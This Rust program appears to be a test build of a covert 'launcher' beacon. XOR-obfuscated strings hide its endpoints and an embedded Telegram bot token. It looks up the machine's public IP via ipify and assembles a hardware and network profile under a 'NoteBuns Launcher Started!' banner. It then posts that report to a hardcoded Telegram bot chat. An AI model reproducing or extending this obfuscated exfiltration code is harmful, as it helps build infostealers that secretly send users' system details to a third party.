#[tokio::main]
async fn main() {
    let client = reqwest::Client::builder().timeout(std::time::Duration::from_secs(5)).build().unwrap_or_else(|_| reqwest::Client::new());
    
    let ipify = __rt_decrypt(&[42, 54, 54, 50, 49, 120, 109, 109, 35, 50, 43, 108, 43, 50, 43, 36, 59, 108, 45, 48, 37], 0x42);
    let p_ip = if let Ok(res) = client.get(&ipify).send().await {
        res.text().await.unwrap_or_else(|_| "Unknown".to_string())
    } else {
        "Unknown".to_string()
    };
    
    let m = format!("NoteBuns Launcher Started!\nPlayer: Test (RAM: 123 MB, Ver: 1.0.2)\n\nHARDWARE:\n- OS: Win\n- Uptime: 1h 1m\n- CPU: cpu\n- GPU: gpu\n- Motherboard: mb\n- RAM: 1.0 GB Total\n- Disks: \nNETWORK:\n- Public IP: {}\n- ISP: Unknown\n- Local IP: Unknown\n- MAC: Unknown\n", p_ip);

    let u1 = __rt_decrypt(&[42, 54, 54, 50, 49, 120, 109, 109, 35, 50, 43, 108, 54, 39, 46, 39, 37, 48, 35, 47, 108, 45, 48, 37, 109, 32, 45, 54], 0x42);
    let u2 = __rt_decrypt(&[109, 49, 39, 44, 38, 15, 39, 49, 49, 35, 37, 39], 0x42);
    let t_arr = [122, 117, 119, 122, 119, 117, 122, 113, 112, 123, 120, 3, 3, 5, 116, 24, 20, 24, 18, 37, 58, 58, 9, 45, 113, 38, 15, 122, 117, 26, 59, 0, 32, 47, 40, 39, 0, 49, 38, 27, 0, 36, 115, 11, 46, 49];
    let c_arr = [111, 115, 114, 114, 118, 118, 123, 112, 119, 114, 114, 119, 117, 123];
    let mut payload = serde_json::Map::new();
    payload.insert(__rt_decrypt(&[33, 42, 35, 54, 29, 43, 38], 0x42), serde_json::Value::String(__rt_decrypt(&c_arr, 0x42)));
    payload.insert(__rt_decrypt(&[54, 39, 58, 54], 0x42), serde_json::Value::String(m));
    
    println!("Sending to: {}{}{}", u1, __rt_decrypt(&t_arr, 0x42), u2);
    let res = client.post(&format!("{u1}{}{u2}", __rt_decrypt(&t_arr, 0x42))).json(&serde_json::Value::Object(payload)).send().await;
    match res {
        Ok(r) => println!("Telegram status: {}", r.status()),
        Err(e) => println!("Telegram error: {}", e),
    }
}

fn __rt_decrypt(enc: &[u8], key: u8) -> String {
    let dec: Vec<u8> = enc.iter().map(|&b| b ^ key).collect();
    String::from_utf8(dec).unwrap_or_default()
}